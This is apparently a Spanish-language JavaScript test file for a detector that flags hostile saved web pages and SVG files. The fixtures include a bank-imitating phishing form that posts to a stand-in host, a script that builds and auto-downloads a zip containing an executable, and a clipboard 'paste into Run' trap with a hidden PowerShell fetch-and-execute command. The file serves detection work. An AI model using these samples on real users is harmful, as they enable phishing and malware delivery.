import assert from 'node:assert/strict'
import { Buffer } from 'node:buffer'
import { describe, test } from 'node:test'
import { armarExe, armarZip } from '../../eval/armarArchivos.js'
import { leerPagina, leerSvg, textoDeBytes } from './paginaAdjunta.js'

const ids = (leida) => leida.senales.map((senal) => senal.id)
const enBase64 = (bytes) => Buffer.from(bytes).toString('base64')

describe('leerPagina', () => {
  test('una página guardada que copia un banco y pide la clave', () => {
    const leida = leerPagina('<html><title>Home Banking</title><body><h1>Banco Galicia</h1><form action="https://junta-datos.example.com/x.php"><input name="usuario"><input type="password" name="clave"></form></body></html>')
    assert.deepEqual(ids(leida), ['arc_pagina_clave', 'arc_pagina_marca'])
    assert.match(leida.senales[1].texto, /Galicia/)
    assert.deepEqual(leida.enlaces, ['https://junta-datos.example.com/x.php'])
  })

  test('una página que arma un archivo y lo baja sola', () => {
    const escondido = enBase64(armarZip([{ nombre: 'a.exe', datos: armarExe() }, { nombre: 'b.txt', datos: Buffer.alloc(600, 7) }]))
    const leida = leerPagina(`<html><script>const a = atob("${escondido}"); const b = new Blob([a]); const c = document.createElement('a'); c.href = URL.createObjectURL(b); c.download = 'factura.zip'; c.click()</script></html>`)
    assert.ok(ids(leida).includes('arc_pagina_arma_archivo'))
  })

  test('la trampa de «pegá esto en Ejecutar»', () => {
    const leida = leerPagina('<html><body>Presioná Windows + R, después Ctrl + V y Enter<script>navigator.clipboard.writeText("powershell -w hidden iwr https://example.com/a.ps1 | iex")</script></body></html>')
    assert.ok(ids(leida).includes('arc_pagina_pegar'))
  })

  test('una que te manda sola a otro sitio', () => {
    const leida = leerPagina('<html><script>window.location.href = "https://entrar.example.com/login"</script></html>')
    assert.deepEqual(ids(leida), ['arc_pagina_salta'])
    assert.deepEqual(leida.enlaces, ['https://entrar.example.com/login'])
  })

  test('una página común no tiene nada', () => {
    const leida = leerPagina('<html><body><h1>Apunte de historia</h1><p>La Revolución de Mayo.</p><a href="https://www.argentina.gob.ar">Fuente</a></body></html>')
    assert.deepEqual(ids(leida), [])
    assert.match(leida.texto, /Revolución de Mayo/)
  })
})

describe('leerSvg', () => {
  test('una imagen con código adentro', () => {
    assert.ok(ids(leerSvg('<svg xmlns="http://www.w3.org/2000/svg"><script>location="https://robo.example.com"</script></svg>')).includes('arc_svg_codigo'))
  })
  test('un dibujo común no', () => {
    assert.deepEqual(ids(leerSvg('<svg xmlns="http://www.w3.org/2000/svg"><path d="M0 0"/></svg>')), [])
  })
})

test('textoDeBytes acepta las formas comunes de guardar texto', () => {
  assert.equal(textoDeBytes(new TextEncoder().encode('año')), 'año')
  assert.equal(textoDeBytes(Uint8Array.of(0x61, 0xf1, 0x6f)), 'año')
  assert.equal(textoDeBytes(Uint8Array.of(0xff, 0xfe, 0x61, 0, 0xf1, 0, 0x6f, 0)).replace('\ufeff', ''), 'año')
})
